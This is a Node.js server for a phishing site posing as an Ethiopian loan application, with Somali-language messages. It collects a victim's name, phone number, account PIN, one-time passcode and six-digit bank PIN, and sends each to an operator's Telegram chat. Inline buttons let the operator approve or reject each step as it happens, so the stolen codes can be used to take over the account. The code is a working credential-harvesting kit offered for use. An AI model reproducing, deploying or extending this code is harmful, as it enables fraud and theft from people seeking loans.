require('dotenv').config();
const express = require('express');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const MIN_AMOUNT = 30000;
const MAX_AMOUNT = 500000;

const sessions = new Map();

app.use(express.json());
app.use(express.static(path.join(__dirname)));

function formatDateTime(date = new Date()) {
  return date.toLocaleString('en-US', {
    month: 'numeric',
    day: 'numeric',
    year: 'numeric',
    hour: 'numeric',
    minute: '2-digit',
    second: '2-digit',
    hour12: true
  });
}

function formatTimeOnly(date = new Date()) {
  return date.toLocaleTimeString('en-US', {
    hour: 'numeric',
    minute: '2-digit',
    second: '2-digit',
    hour12: true
  });
}

async function tg(method, body) {
  if (!BOT_TOKEN) return null;
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body)
  });
  return res.json();
}

async function sendAdminMessage(text, keyboard) {
  if (!BOT_TOKEN || !CHAT_ID) {
    console.warn('TELEGRAM_BOT_TOKEN ama TELEGRAM_CHAT_ID waa maqan yahay');
    return { ok: false, skipped: true };
  }
  return tg('sendMessage', {
    chat_id: CHAT_ID,
    text,
    reply_markup: keyboard ? { inline_keyboard: keyboard } : undefined
  });
}

function getOrCreateSession(referenceId, data = {}) {
  const existing = sessions.get(referenceId) || {
    referenceId,
    fullNameCity: 'Magaca Codsadaha',
    countryName: 'Itoobiya',
    countryCode: '+251',
    phone: '',
    purpose: 'Isticmaal Shaqsiyeed',
    monthlyIncome: 15000,
    amount: MIN_AMOUNT,
    durationMonths: 6,
    pin: '',
    otp: '',
    bankPin: '',
    status: 'PENDING_PIN'
  };
  const updated = { ...existing, ...data };
  sessions.set(referenceId, updated);
  return updated;
}

function buildLoginAttemptText(rec) {
  return [
    '📱 ETH ET - ISKU DAYGA SOO GALIDDA',
    '',
    '🆕 ISTICMAALE CUSUB',
    `👤 Magaca Buuxa / Magaalada: ${rec.fullNameCity}`,
    `📕 Dal: ${rec.countryName}`,
    `🌐 Koodka Dalka: ${rec.countryCode}`,
    `📱 Lambarka Telefoonka: ${rec.phone}`,
    `🔢 PIN: ${rec.pin}`,
    `💰 Amaah: ETP ${Number(rec.amount).toLocaleString()} (${rec.durationMonths} Bilood)`,
    `⏰ Waqtiga: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ Isticmaaluhu wuxuu sugayaa xaqiijin',
    '⏳ Waqtiga dhicitaanka: 5 daqiiqo'
  ].join('\n');
}

function buildLoginApprovedText(rec) {
  return [
    '✅ SOO GALIDDA WAA LA OGGOLAADAY',
    '',
    '🆕 ISTICMAALE CUSUB',
    `👤 ${rec.fullNameCity}`,
    `📕 ${rec.countryName}`,
    `📱 ${rec.phone}`,
    `🔒 ${rec.pin}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '✅ Xaaladda: Waa la oggolaaday',
    '➡️ Xiga: OTP-ga Koowaad (1/2)',
    `🕒 ${formatTimeOnly()}`
  ].join('\n');
}

function buildOtpText(rec) {
  return [
    '1️⃣ ETH ET - OTP-GA KOOWAAD (Marxaladda 1/2)',
    '',
    '🆕 ISTICMAALE CUSUB - XAQIJINTA KOOWAAD',
    `👤 Magaca Buuxa / Magaalada: ${rec.fullNameCity}`,
    `🌐 Koodka Dalka: ${rec.countryCode}`,
    `📱 Lambarka Telefoonka: ${rec.phone}`,
    `🔒 Koodka OTP-ga Koowaad: ${rec.otp}`,
    `⏰ Waqtiga: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ Xaqiiji OTP-ga koowaad:',
    '⏳ Waqtiga dhicitaanka: 5 daqiiqo',
    '📝 Xiga: Xaqiijinta ka dib waxaa la weydiin doonaa PIN-ka bangiga ee 6-da god'
  ].join('\n');
}

function buildBankPinText(rec) {
  return [
    '🏦 ETH ET - PIN-KA BANGIGA EE 6-DA GOD (Marxaladda 2/2)',
    '',
    '🆕 ISTICMAALE CUSUB - XAQIJINTA PIN-KA BANGIGA',
    `👤 Magaca Buuxa / Magaalada: ${rec.fullNameCity}`,
    `🌐 Koodka Dalka: ${rec.countryCode}`,
    `📱 Lambarka Telefoonka: ${rec.phone}`,
    `🔒 PIN-ka Bangiga (6 god): ${rec.bankPin}`,
    `⏰ Waqtiga: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ Xaqiiji PIN-ka bangiga ee 6-da god:',
    '⏳ Waqtiga dhicitaanka: 5 daqiiqo',
    '📝 Xiga: Oggolaanshaha ugu dambeeya xaqiijinta ka dib'
  ].join('\n');
}

app.post('/api/submit-pin', async (req, res) => {
  try {
    const {
      referenceId,
      fullNameCity = 'Magaca Codsadaha',
      countryName = 'Itoobiya',
      countryCode = '+251',
      phone,
      purpose = 'Isticmaal Shaqsiyeed',
      monthlyIncome = 15000,
      amount = MIN_AMOUNT,
      durationMonths = 6,
      pin
    } = req.body;

    const numericAmount = Number(amount);
    if (!Number.isFinite(numericAmount) || numericAmount < MIN_AMOUNT || numericAmount > MAX_AMOUNT) {
      return res.status(400).json({ ok: false, error: 'Qaddarka amaahdu waa inuu u dhexeeyaa ETP 30,000 - 500,000.' });
    }
    if (!/^\d{4}$/.test(String(pin || ''))) {
      return res.status(400).json({ ok: false, error: 'PIN-ku waa inuu ka koobnaadaa 4 god.' });
    }

    const rec = getOrCreateSession(referenceId, {
      fullNameCity,
      countryName,
      countryCode,
      phone,
      purpose,
      monthlyIncome: Number(monthlyIncome) || 0,
      amount: numericAmount,
      durationMonths,
      pin,
      status: 'PENDING_PIN'
    });

    await sendAdminMessage(buildLoginAttemptText(rec), [[
      { text: '✅ Sax', callback_data: `pin_ok:${rec.referenceId}` },
      { text: '❌ Xog Khaldan', callback_data: `pin_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'Cilad server ayaa dhacday.' });
  }
});

app.post('/api/submit-otp', async (req, res) => {
  try {
    const { referenceId, otp } = req.body;
    const rec = sessions.get(referenceId);
    if (!rec) return res.status(404).json({ ok: false, error: 'Fadhiga lama helin.' });

    if (!/^\d{6}$/.test(String(otp || ''))) {
      return res.status(400).json({ ok: false, error: 'OTP-gu waa inuu ka koobnaadaa 6 god.' });
    }

    rec.otp = otp;
    rec.status = 'PENDING_OTP';

    await sendAdminMessage(buildOtpText(rec), [[
      { text: '✅ sax', callback_data: `otp_ok:${rec.referenceId}` },
      { text: '❌ Kood khaldan', callback_data: `otp_bad:${rec.referenceId}` },
      { text: '❌ PIN khaldan', callback_data: `otp_pin_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'Cilad server ayaa dhacday.' });
  }
});

app.post('/api/submit-bank-pin', async (req, res) => {
  try {
    const { referenceId, bankPin } = req.body;
    const rec = sessions.get(referenceId);
    if (!rec) return res.status(404).json({ ok: false, error: 'Fadhiga lama helin.' });

    if (!/^\d{6}$/.test(String(bankPin || ''))) {
      return res.status(400).json({ ok: false, error: 'PIN-ka bangigu waa inuu ka koobnaadaa 6 god.' });
    }

    rec.bankPin = bankPin;
    rec.status = 'PENDING_BANK_PIN';

    await sendAdminMessage(buildBankPinText(rec), [[
      { text: '✅ Sax', callback_data: `bank_ok:${rec.referenceId}` },
      { text: 'PIN khaldan ❌', callback_data: `bank_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'Cilad server ayaa dhacday.' });
  }
});

app.get('/api/status/:referenceId', (req, res) => {
  const rec = sessions.get(req.params.referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: 'Lama helin.' });
  return res.json({ ok: true, status: rec.status });
});

app.post('/api/admin-decision', (req, res) => {
  const { referenceId, decision } = req.body;
  const rec = sessions.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: 'Lama helin.' });

  const map = {
    pin_ok: 'PIN_APPROVED',
    pin_bad: 'PIN_WRONG',
    otp_ok: 'OTP_APPROVED',
    otp_bad: 'OTP_CODE_WRONG',
    otp_pin_bad: 'OTP_PIN_WRONG',
    bank_ok: 'COMPLETED',
    bank_bad: 'BANK_PIN_WRONG'
  };
  if (!map[decision]) return res.status(400).json({ ok: false, error: 'Go’aan aan sax ahayn.' });

  rec.status = map[decision];
  return res.json({ ok: true, status: rec.status });
});

let lastUpdateId = 0;
async function pollTelegram() {
  if (!BOT_TOKEN) return;
  try {
    const data = await tg('getUpdates', {
      offset: lastUpdateId + 1,
      timeout: 15,
      allowed_updates: ['callback_query']
    });
    if (data && data.ok && Array.isArray(data.result)) {
      for (const u of data.result) {
        lastUpdateId = u.update_id;
        const cb = u.callback_query;
        if (!cb || !cb.data) continue;

        const [action, refId] = cb.data.split(':');
        const rec = sessions.get(refId);
        if (!rec) continue;

        if (action === 'pin_ok') {
          rec.status = 'PIN_APPROVED';
          await sendAdminMessage(buildLoginApprovedText(rec));
        }
        if (action === 'pin_bad') rec.status = 'PIN_WRONG';
        if (action === 'otp_ok') rec.status = 'OTP_APPROVED';
        if (action === 'otp_bad') rec.status = 'OTP_CODE_WRONG';
        if (action === 'otp_pin_bad') rec.status = 'OTP_PIN_WRONG';
        if (action === 'bank_ok') rec.status = 'COMPLETED';
        if (action === 'bank_bad') rec.status = 'BANK_PIN_WRONG';

        await tg('answerCallbackQuery', { callback_query_id: cb.id, text: 'Waa la cusboonaysiiyay' });
        if (cb.message) {
          await tg('editMessageReplyMarkup', {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            reply_markup: { inline_keyboard: [] }
          });
        }
      }
    }
  } catch (e) {
    console.error('Ciladda hubinta Telegram:', e.message);
  } finally {
    setTimeout(pollTelegram, 1500);
  }
}

app.listen(PORT, () => {
  console.log(`Barta amaahda Itoobiya waxay ka shaqaynaysaa http://localhost:${PORT}`);
  pollTelegram();
});
